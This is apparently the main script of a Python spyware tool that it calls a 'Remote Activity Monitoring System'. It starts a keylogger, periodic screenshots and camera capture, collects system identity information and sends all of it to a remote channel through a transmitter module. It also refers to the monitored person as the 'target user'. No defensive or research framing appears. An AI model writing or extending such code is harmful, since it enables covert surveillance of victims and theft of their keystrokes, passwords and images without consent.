import time
import sys
from logger import KeyLogger
from screenshot import start_screenshotter
from camera import start_camera
from sysinfo import get_system_info
from config import ENABLE_KEYLOGGER, ENABLE_SCREENSHOT, ENABLE_CAMERA
from transmitter import send_message, start_syncer

def main():
    print("[*] Starting Remote Activity Monitoring System...")
    
    # Start Offline Sync Thread
    start_syncer()
    
    # 3. Send Identity Info
    identity_msg = get_system_info()
    send_message(identity_msg)
    
    send_message("🚀 **Monitoring System Active**")

    try:
        # Start screenshot thread if enabled
        if ENABLE_SCREENSHOT:
            print("[+] Screenshots Enabled")
            start_screenshotter()
            
        # Start camera thread if enabled
        if ENABLE_CAMERA:
            print("[+] Camera Enabled")
            start_camera()

        # Start keylogger if enabled (runs in main thread)
        if ENABLE_KEYLOGGER:
            print("[+] Keylogger Enabled")
            logger = KeyLogger()
            logger.start()
        else:
            # If keylogger is disabled, we need to keep the main thread alive
            print("[!] Keylogger Disabled. Running background tasks only.")
            while True:
                time.sleep(1)

    except KeyboardInterrupt:
        print("\n[*] Stopping...")
        send_message("🛑 **Monitoring System Stopped** by target user.")
        sys.exit()

if __name__ == "__main__":
    main()
